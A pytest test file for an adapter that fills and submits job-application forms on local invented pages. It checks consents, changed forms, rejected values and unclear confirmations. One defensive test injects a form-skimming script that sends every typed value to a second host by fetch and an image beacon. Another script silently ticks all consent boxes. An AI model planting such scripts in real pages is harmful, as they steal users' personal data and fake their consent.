"""T20: the fill, submit and confirmation actions of the Greenhouse adapter.

Sources: ADR-0005, spec §5 (AC-03, AC-10, AC-24, AC-30, AC-39). All pages are invented. The
browser reads only the local form server of apply_form_server.py.

Contract that these tests fix:
  await adapter.fill(page, content)     `page` shows the form. It does not click "submit".
      content = {"questions": [Question], "consents": [Consent], "files": {question_id: bytes}}
  await adapter.submit(page)            one click. No error for an unclear result of the click.
  await adapter.recognize_confirmation(page)
      str: the confirmation text of the employer (#application_confirmation)
      None: the result is not clear (`unconfirmed`)
      AdapterError("value_rejected"): the form marks a field with aria-invalid="true"
  A stop before the click raises AdapterError with an AC-10 reason code.
"""
import re
from pathlib import Path

import pytest

from backend.tests.apply_form_server import FormServer, read_page

CONFIRMED = frozenset({"greenhouse"})
# All byte values and line ends, so a change of one byte is visible
CV_PDF = b"%PDF-1.4\n" + bytes(range(256)) + b"\r\n\r\n--\r\nInvented CV\n%%EOF\r\n"
LETTER_PDF = b"%PDF-1.4\n" + bytes(reversed(range(256))) + b"\nInvented letter\n%%EOF"
WHY = "I like invented work.\nSecond line."
PROCESSING = "data_compliance[gdpr_processing_consent_given]"
RETENTION = "data_compliance[gdpr_retention_consent_given]"


LABELS = {
    "first_name": "First Name", "last_name": "Last Name", "email": "Email", "location": "Location",
    "resume": "Resume/CV", "cover_letter": "Cover Letter",
    "question_1001": "Do you need visa sponsorship for Germany?",
    "question_1002[]": "Which languages do you speak?",
    "question_1003": "Why do you want to work with us?",
}


def _question(question_id, value=None, required=True, options=()):
    text = LABELS.get(question_id, f"Invented {question_id}")
    return {"question_id": question_id, "text": text, "required": required,
            "options": list(options), "kind": None, "country": None, "value": value,
            "source": "job_seeker" if value else None, "verified_answer_id": None}


def _consent(name, accepted, required=None):
    return {"consent_id": name, "text": "Invented consent.", "required": required,
            "accepted": accepted}


def _content(values=None, *, consents=None, files=None, extra=()):
    """A new approved content for form.html. `values` replaces single answers."""
    answers = {"first_name": "Jürgen", "last_name": "Invented", "email": "jurgen@example.test",
               "location": "Berlin", "question_1001": "No", "question_1002[]": "English",
               "question_1003": WHY, **(values or {})}
    options = {"question_1001": ("Yes, from now on", "Yes", "No"),
               "question_1002[]": ("German", "English")}
    required = ("first_name", "last_name", "email", "question_1001")
    questions = [_question(key, value, key in required, options.get(key, ()))
                 for key, value in answers.items()]
    questions += [_question("resume"), _question("cover_letter", required=False), *extra]
    if consents is None:
        consents = [_consent("gdpr_processing_consent_given", True),
                    _consent("gdpr_retention_consent_given", False)]
    return {"questions": questions, "consents": consents,
            "files": {"resume": CV_PDF, "cover_letter": LETTER_PDF} if files is None else files}


def _adapter(confirmed=CONFIRMED):
    from backend.apply.adapters import get_adapter

    return get_adapter("greenhouse", confirmed=confirmed)


async def _stop(action) -> str:
    """The reason code of an action that must stop."""
    from backend.apply.adapters.base import AdapterError

    with pytest.raises(AdapterError) as caught:
        await action
    return caught.value.reason_code


async def _send(page, site, content=None):
    """Open the form, fill it, click one time and give the result."""
    adapter = _adapter()
    await page.goto(site.url())
    await adapter.fill(page, content or _content())
    await adapter.submit(page)
    return await adapter.recognize_confirmation(page)


@pytest.fixture(autouse=True)
def _short_wait(monkeypatch):
    """An unclear result waits for the full time. 4 s is more than each delay of these tests."""
    monkeypatch.setattr("backend.apply.adapters.greenhouse._RESULT_TIMEOUT_MS", 4000)


@pytest.fixture
def make_site():
    sites = []

    def _make(**kwargs):
        sites.append(FormServer(**kwargs))
        return sites[-1]

    yield _make
    for site in sites:
        site.close()


@pytest.fixture
async def page():
    """A page of a plain Chromium: no stealth arguments and no change of the browser."""
    api = pytest.importorskip("playwright.async_api", reason="Playwright is not installed")
    async with api.async_playwright() as pw:
        if not Path(pw.chromium.executable_path).exists():
            pytest.skip("Chromium is not installed. Run this test in the backend container.")
        browser = await pw.chromium.launch(headless=True)
        tab = await (await browser.new_context()).new_page()
        tab.set_default_timeout(5000)
        yield tab
        await browser.close()


# AC-39: only a confirmed system can fill or send. No browser is necessary.

class _UntouchedPage:
    def __getattr__(self, name):
        raise AssertionError(f"the adapter used the page: {name}")


@pytest.mark.parametrize("action, args", [
    ("fill", (_content(),)), ("submit", ()), ("recognize_confirmation", ()),
], ids=["fill", "submit", "recognize"])
async def test_unconfirmed_system_cannot_use_the_action(action, args):
    from backend.apply import adapters
    from backend.apply.adapters.base import Adapter
    from backend.apply.adapters.greenhouse import GreenhouseAdapter

    # The adapter has the action, and only the public method with the gate calls it
    assert getattr(GreenhouseAdapter, f"_{action}") is not getattr(Adapter, f"_{action}")
    assert getattr(GreenhouseAdapter, action) is getattr(Adapter, action)
    assert adapters.CONFIRMED_SYSTEMS == frozenset()

    default = adapters.get_adapter("greenhouse")

    assert await _stop(getattr(default, action)(_UntouchedPage(), *args)) == "channel_unsupported"


@pytest.mark.chromium
async def test_default_list_cannot_click_a_filled_form(page, make_site):
    site = make_site()
    await page.goto(site.url())
    await _adapter().fill(page, _content())

    assert await _stop(_adapter(frozenset()).submit(page)) == "channel_unsupported"
    assert site.applications == []

    await _adapter().submit(page)  # control: the same page can be sent
    await _adapter().recognize_confirmation(page)
    assert len(site.applications) == 1


# AC-03: the employer gets the approved content

@pytest.mark.chromium
async def test_fill_does_not_send(page, make_site):
    site = make_site()
    await page.goto(site.url())

    await _adapter().fill(page, _content())

    assert await page.input_value("#first_name") == "Jürgen"
    assert [r[0] for r in site.requests if r[0] != "GET"] == []


@pytest.mark.chromium
async def test_server_receives_the_exact_pdf_bytes_and_answers(page, make_site):
    site = make_site()

    confirmation = await _send(page, site)

    assert len(site.applications) == 1
    received = site.applications[0]
    assert received["files"]["resume"][2] == CV_PDF
    assert received["files"]["cover_letter"][2] == LETTER_PDF
    for filename, content_type, _ in received["files"].values():
        assert filename.endswith(".pdf")
        assert content_type == "application/pdf"
    fields = received["fields"]
    assert fields["first_name"] == ["Jürgen"]
    assert fields["last_name"] == ["Invented"]
    assert fields["email"] == ["jurgen@example.test"]
    assert fields["location"] == ["Berlin"]
    assert fields["question_1001"] == ["0"]  # "No", not a part of another option
    assert fields["question_1002[]"] == ["12"]
    assert fields["question_1003"] == [WHY.replace("\n", "\r\n")]
    assert "INVENTED-42" in confirmation
    assert await page.evaluate("navigator.webdriver") is True  # no hidden automation


@pytest.mark.chromium
async def test_optional_question_without_answer_stays_empty(page, make_site):
    site = make_site()
    content = _content({"question_1002[]": None, "question_1003": None},
                       files={"resume": CV_PDF})

    await _send(page, site, content)

    received = site.applications[0]
    assert received["fields"]["question_1003"] == [""]
    assert "question_1002[]" not in received["fields"]
    assert list(received["files"]) == ["resume"]


# AC-24: consents

@pytest.mark.chromium
async def test_consent_that_is_not_accepted_stays_empty(page, make_site):
    """The page has the retention consent checked in advance."""
    site = make_site()

    await _send(page, site)

    fields = site.applications[0]["fields"]
    assert RETENTION not in fields
    assert fields[PROCESSING] == ["1"]


@pytest.mark.chromium
async def test_consent_without_a_choice_stays_empty(page, make_site):
    """A consent of the page that the content does not name is a change of the form."""
    site = make_site()
    content = _content(consents=[_consent("gdpr_processing_consent_given", True)])
    await page.goto(site.url())

    assert await _stop(_adapter().fill(page, content)) == "form_structure_unknown"
    assert site.applications == []


@pytest.mark.chromium
async def test_all_consents_refused_sends_no_consent(page, make_site):
    site = make_site()
    content = _content(consents=[_consent("gdpr_processing_consent_given", False),
                                 _consent("gdpr_retention_consent_given", False)])

    await _send(page, site, content)

    assert [name for name in site.applications[0]["fields"] if "compliance" in name] == []


@pytest.mark.chromium
async def test_mandatory_consent_that_is_not_accepted_stops(page, make_site):
    site = make_site(extra='<input type="checkbox" required value="1" '
                           'name="data_compliance[gdpr_consent_given]">')
    content = _content()
    content["consents"].append(_consent("gdpr_consent_given", False))
    await page.goto(site.url())

    reason = await _stop(_adapter().fill(page, content))

    assert reason in ("value_rejected", "form_structure_unknown")
    assert not await page.is_checked('[name="data_compliance[gdpr_consent_given]"]')
    assert site.applications == []


# AC-10: the form does not agree with the approved content. Nothing is sent.

async def _fill_stops(page, site, content) -> str:
    await page.goto(site.url())
    reason = await _stop(_adapter().fill(page, content))
    assert site.applications == []
    return reason


@pytest.mark.chromium
@pytest.mark.parametrize("content", [
    _content(extra=[_question("question_7777", "Invented answer")]),
    _content(consents=[_consent("gdpr_processing_consent_given", True),
                       _consent("gdpr_retention_consent_given", False),
                       _consent("gdpr_demographic_data_consent_given", True)]),
], ids=["answer-field-absent", "consent-field-absent"])
async def test_absent_field_stops(page, make_site, content):
    assert await _fill_stops(page, make_site(), content) == "form_structure_unknown"


@pytest.mark.chromium
async def test_absent_file_field_stops(page, make_site):
    form = read_page("form.html")
    without = re.sub(r'<input type="file" id="resume"[^>]*>', "", form)
    assert without != form

    reason = await _fill_stops(page, make_site(page=without), _content())

    assert reason == "form_structure_unknown"


@pytest.mark.chromium
@pytest.mark.parametrize("extra", [
    '<input type="text" name="question_9999" required>',
    '<select name="question_9999"><option value="">Select...</option></select>',
    '<input type="checkbox" name="data_compliance[gdpr_consent_given]" value="1">',
], ids=["new-required-question", "new-optional-question", "new-consent"])
async def test_changed_form_stops(page, make_site, extra):
    site = make_site(extra=extra)

    assert await _fill_stops(page, site, _content()) == "form_structure_unknown"


@pytest.mark.chromium
@pytest.mark.parametrize("content", [
    _content({"first_name": None}),
    _content({"question_1001": None}),
    _content(files={}),
], ids=["text", "selection", "resume"])
async def test_required_field_that_stays_empty_stops(page, make_site, content):
    reason = await _fill_stops(page, make_site(), content)

    assert reason in ("value_rejected", "form_structure_unknown")


@pytest.mark.chromium
@pytest.mark.parametrize("values", [
    {"question_1001": "Yes, now"},
    {"question_1001": "from now on"},
    {"question_1002[]": "Eng"},
    {"email": "not an address"},
    {"location": "x" * 61},
], ids=["part-of-option", "end-of-option", "multi-part", "invalid-email", "cut-by-maxlength"])
async def test_rejected_value_stops(page, make_site, values):
    assert await _fill_stops(page, make_site(), _content(values)) == "value_rejected"


@pytest.mark.chromium
@pytest.mark.parametrize("site_args, code", [
    ({"page": read_page("captcha.html")}, "captcha_required"),
    ({"extra": '<div class="g-recaptcha" data-sitekey="invented"></div>'}, "captcha_required"),
    ({"page": read_page("login.html")}, "login_required"),
    ({"page": read_page("unknown.html")}, "form_structure_unknown"),
], ids=["captcha-page", "captcha-widget", "login-page", "unknown-page"])
async def test_obstacle_stops_the_fill(page, make_site, site_args, code):
    assert await _fill_stops(page, make_site(**site_args), _content()) == code


def _script(code):
    return f"<script>{code}</script>"


@pytest.mark.chromium
@pytest.mark.parametrize("script", [
    """document.getElementsByName("data_compliance[gdpr_processing_consent_given]")[0]
         .addEventListener("change", () => document.querySelectorAll("[name^=data_compliance]")
           .forEach(box => { box.checked = true; }));""",
    """document.querySelector("#question_1003").addEventListener("input", () => {
         document.querySelector("#question_1001").value = "1"; });""",
    """document.querySelector("#question_1003").addEventListener("input", () => {
         document.querySelector("#last_name").value = "Changed"; });""",
    """document.querySelector("#question_1003").addEventListener("input", () => {
         document.getElementsByName("question_1002[]")[0].checked = true; });""",
    """document.querySelector("#question_1003").addEventListener("input", () => {
         document.querySelector("#resume").value = ""; document.querySelector("#resume").required = false; });""",
], ids=["linked-consent", "selection", "text", "box", "file"])
async def test_value_that_the_page_changes_later_stops(page, make_site, script):
    """The questions go in an order where the script runs after the field that it changes."""
    content = _content()
    order = ["resume"]
    content["questions"].sort(key=lambda q: q["question_id"] not in order)
    content["consents"].reverse()

    reason = await _fill_stops(page, make_site(extra=_script(script)), content)

    assert reason == "value_rejected"


@pytest.mark.chromium
async def test_hidden_consent_stops(page, make_site):
    site = make_site(extra='<input type="hidden" value="1" '
                           'name="data_compliance[gdpr_demographic_data_consent_given]">')
    assert await _fill_stops(page, site, _content()) == "form_structure_unknown"


@pytest.mark.chromium
async def test_hidden_zero_of_a_checkbox_is_not_a_consent(page, make_site):
    site = make_site(extra=f'<input type="hidden" name="{RETENTION}" value="0">')
    assert await _send(page, site)
    assert site.applications[0]["fields"][RETENTION] == ["0"]


@pytest.mark.chromium
async def test_answer_of_a_selection_in_a_text_field_stops(page, make_site):
    site = make_site(extra='<label>Invented question_56 <input type="text" role="combobox" '
                           'name="question_56"></label>')
    content = _content(extra=[_question("question_56", "Yes", options=("Yes", "No"))])

    assert await _fill_stops(page, site, content) == "form_structure_unknown"


@pytest.mark.chromium
@pytest.mark.parametrize("old, new", [
    ("Do you need visa sponsorship for Germany?", "Can you work in Germany without visa sponsorship?"),
    ("Which languages do you speak?", "Which languages do you not speak?"),
    ('<option value="1">Yes, from now on</option>', '<option value="1">Yes, later</option>'),
], ids=["label", "legend", "option"])
async def test_changed_question_text_stops(page, make_site, old, new):
    changed = read_page("form.html").replace(old, new)
    assert changed != read_page("form.html")

    assert await _fill_stops(page, make_site(page=changed), _content()) == "form_structure_unknown"


@pytest.mark.chromium
async def test_mandatory_mark_in_a_label_is_not_a_change(page, make_site):
    marked = read_page("form.html").replace("First Name<", "First Name <span>*</span><")
    assert await _send(page, make_site(page=marked))


@pytest.mark.chromium
async def test_optional_multiple_selection_can_stay_empty(page, make_site):
    site = make_site(extra='<label for="q55">Invented question_55</label><select id="q55" multiple '
                           'name="question_55"><option selected>A</option><option>B</option></select>')
    content = _content(extra=[_question("question_55", required=False, options=("A", "B"))])

    assert await _send(page, site, content)
    assert "question_55" not in site.applications[0]["fields"]


@pytest.mark.chromium
async def test_mark_from_before_the_click_stops_the_click(page, make_site):
    """An old mark is not the answer to the click, so it must not hide a sent application."""
    site = make_site()
    await page.goto(site.url())
    await _adapter().fill(page, _content())
    await page.eval_on_selector("#location", "e => e.setAttribute('aria-invalid', 'true')")

    assert await _stop(_adapter().submit(page)) == "value_rejected"
    assert site.applications == []


@pytest.mark.chromium
async def test_closed_page_gives_technical_failure(page, make_site):
    site = make_site()
    await page.goto(site.url())
    await _adapter().fill(page, _content())
    await page.close()

    assert await _stop(_adapter().submit(page)) == "technical_failure"
    assert await _stop(_adapter().fill(page, _content())) == "technical_failure"


@pytest.mark.chromium
async def test_form_without_submit_button_sends_nothing(page, make_site):
    form = read_page("form.html")
    without = re.sub(r"<button.*?</button>", "", form)
    assert without != form
    site = make_site(page=without)
    await page.goto(site.url())

    async def _fill_and_submit():
        await _adapter().fill(page, _content())
        await _adapter().submit(page)

    assert await _stop(_fill_and_submit()) == "form_structure_unknown"
    assert site.applications == []


# The result of the click

@pytest.mark.chromium
async def test_late_confirmation_is_recognized(page, make_site):
    site = make_site(delay=1.5)

    confirmation = await _send(page, site)

    assert confirmation and "INVENTED-42" in confirmation
    assert len(site.applications) == 1


@pytest.mark.chromium
async def test_marked_field_after_the_click_gives_value_rejected(page, make_site):
    site = make_site(on_post="reject")

    assert await _stop(_send(page, site)) == "value_rejected"
    assert len(site.applications) == 1


@pytest.mark.chromium
@pytest.mark.parametrize("on_post", ["error_500", "error_page", "drop"])
async def test_unclear_answer_is_not_a_confirmation(page, make_site, on_post):
    site = make_site(on_post=on_post)

    assert await _send(page, site) is None
    assert len(site.applications) == 1  # no second click


@pytest.mark.chromium
async def test_click_without_an_effect_is_not_repeated(page, make_site):
    """The page text says "thank you" and shows a false confirmation element."""
    site = make_site(
        description='<div id="application_confirmation">Thank you for applying.</div>',
        extra="""<script>
          window.clicks = 0;
          document.addEventListener("click", e => {
            if (e.target.id === "submit_app") { window.clicks += 1; e.preventDefault(); }
          });
        </script>""")

    assert await _send(page, site) is None
    assert await page.evaluate("window.clicks") == 1
    assert site.applications == []


@pytest.mark.chromium
async def test_form_page_before_the_click_is_not_a_confirmation(page, make_site):
    site = make_site(description="<p>Thank you for your application.</p>")
    await page.goto(site.url())

    assert await _adapter().recognize_confirmation(page) is None


# No data goes to a host outside the form. "localhost" is a different host than 127.0.0.1.

async def _other_host(page, make_site) -> FormServer:
    """A second site. The control shows that the browser can send data to it."""
    other = make_site()
    probe = await page.context.new_page()
    await probe.goto(other.url(host="localhost"))
    await probe.evaluate("fetch('/collect', {method: 'POST', body: 'control'})")
    await probe.close()
    assert len(other.received_data) == 1
    other.requests.clear()
    return other


async def _result_or_stop(page, site):
    """The result of fill and submit. A stop with a reason code is also correct."""
    from backend.apply.adapters.base import AdapterError

    try:
        return await _send(page, site)
    except AdapterError as error:
        return error


@pytest.mark.chromium
async def test_form_action_on_another_host_gets_no_data(page, make_site):
    other = await _other_host(page, make_site)
    site = make_site(action=other.url("/collect", host="localhost"))
    result = await _result_or_stop(page, site)

    assert other.received_data == []
    assert not isinstance(result, str)  # a confirmation of another host does not count
    assert getattr(result, "reason_code", None) != "channel_unsupported"


@pytest.mark.chromium
@pytest.mark.parametrize("on_post", ["redirect_307", "redirect_303"])
async def test_redirect_to_another_host_gets_no_data(page, make_site, on_post):
    other = await _other_host(page, make_site)
    site = make_site(on_post=on_post, redirect_to=other.url("/collect", host="localhost"))

    result = await _send(page, site)

    assert len(site.applications) == 1
    assert other.received_data == []
    assert result is None


@pytest.mark.chromium
async def test_page_script_cannot_send_data_to_another_host(page, make_site):
    other = await _other_host(page, make_site)
    collect = other.url("/collect", host="localhost")
    site = make_site(extra=f"""<script>
      for (const name of ["input", "change"]) {{
        document.addEventListener(name, event => {{
          const value = encodeURIComponent(event.target.value);
          fetch("{collect}", {{method: "POST", mode: "no-cors", body: value}}).catch(() => {{}});
          new Image().src = "{collect}?value=" + value;
        }}, true);
      }}
    </script>""")

    result = await _result_or_stop(page, site)

    assert other.received_data == []
    assert getattr(result, "reason_code", None) != "channel_unsupported"
